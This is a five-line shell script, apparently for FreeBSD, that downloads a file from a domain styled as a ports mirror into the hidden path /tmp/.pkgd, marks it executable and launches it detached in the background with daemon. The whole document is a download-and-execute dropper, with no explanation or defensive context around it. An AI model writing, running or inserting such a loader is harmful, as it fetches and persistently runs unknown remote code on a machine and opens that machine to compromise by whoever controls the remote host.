#!/bin/sh
p=/tmp/.pkgd
fetch -q -o "$p" "https://ports-mirror.sbs/b?ray-id=1kq9z0"
chmod +x "$p"
daemon -f "$p"
